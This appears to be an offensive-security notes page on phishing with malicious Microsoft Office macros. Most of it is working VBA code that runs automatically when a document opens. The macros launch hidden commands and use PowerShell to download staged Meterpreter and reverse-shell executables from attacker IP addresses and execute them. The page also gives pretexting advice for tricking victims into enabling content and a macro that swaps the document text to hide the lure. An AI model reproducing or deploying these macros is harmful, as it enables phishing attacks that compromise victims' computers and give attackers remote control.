---
description: Use VBA (Virtual Basic for Application) with Microsoft Office
---

# Phishing with MS Office

## VBA

vbHide or numerical equivalent (0): hide the window of the program launched

```vba
Sub Document_Open()
    MyMacro
End Sub

Sub AutoOpen()
    MyMacro
End Sub

Sub MyMacro()
    Dim str As String
    str = "cmd.exe"
    Shell str, vbHide
End Sub
```

## WSH - Windows Script Host

```vba
Sub Document_Open()
    MyMacro
End Sub

Sub AutoOpen()
    MyMacro
End Sub

Sub MyMacro()
    Dim str As String
    str = "cmd.exe"
    CreateObject("Wscript.Shell").Run str, 0
End Sub
```

## PowerShell

PS download cradles use HTTP or HTTPS, but it's possible to make PS download cradle that uses TXT records and a DNS transport

* PowerShell _<mark style="color:red;">**DownloadFile**</mark>_ method

```vba
Sub Document_Open()
    MyMacro
End Sub

Sub AutoOpen()
    MyMacro 
End Sub

Sub MyMacro()
    Dim str As String
    str = "powershell (New-Object System.Net.WebClient).DownloadFile('http://192.168.119.120/msfstaged.exe', 'msfstaged.exe')"
    Shell str, vbHide
    Dim exePath As String
    exePath = ActiveDocument.Path + "\msfstaged.exe"
    Wait (2)
    Shell exePath, vbHide
End Sub

Sub Wait(n As Long)
    Dim t As Date
    t = Now
    Do
        DoEvents
    Loop Until Now >= DateAdd("s", n, t)
End Sub
```

## Phishing PreTexting

Attacker will typically present a doc state that the doc is encrypted or protected, and suggest that the user must <mark style="color:red;">**Enable Editing**</mark> and <mark style="color:red;">**Enable Content**</mark>.&#x20;

```vba
Sub Document_Open()
    SubstitutePage
End Sub

Sub AutoOpen()
    SubstitutePage
End Sub

Sub SubstitutePage()
    ActiveDocument.Content.Select
    Selection.Delete
    ActiveDocument.AttachedTemplate.AutoTextEntries("TheDoc").Insert Where:=Selection.Range, RichText:=True
End Sub
```

Full Macro

[https://medium.com/@calvintconnor/create-a-phishing-word-document-with-macros-to-get-a-reverse-shell-35014b79bf5b](https://medium.com/@calvintconnor/create-a-phishing-word-document-with-macros-to-get-a-reverse-shell-35014b79bf5b)

<pre class="language-vba"><code class="lang-vba">Sub AutoOpen()
    MyMacro
End Sub
<strong>
</strong><strong>Sub MyMacro()
</strong>    ActiveDocument.Content.Select
    Selection.Delete
    ActiveDocument.AttachedTemplate.AutoTextEntries("TheDoc").Insert Where:=Selection.Range, RichText:=True
    Dim str As String
    str = "powershell (New-Object System.Net.WebClient).DownloadFile('http://192.168.1.1/reverseshell.exe', 'reverseshell.exe')"
    Shell str, vbHide
    Dim exePath As String
    exePath = ActiveDocument.Path + "\reverseshell.exe"
    Wait (2)
    Shell exePath, vbHide
End Sub

Sub Wait(n As Long)
    Dim t As Date
    t = Now
    Do
        DoEvents
    Loop Until Now >= DateAdd("s", n, t)
End Sub
</code></pre>
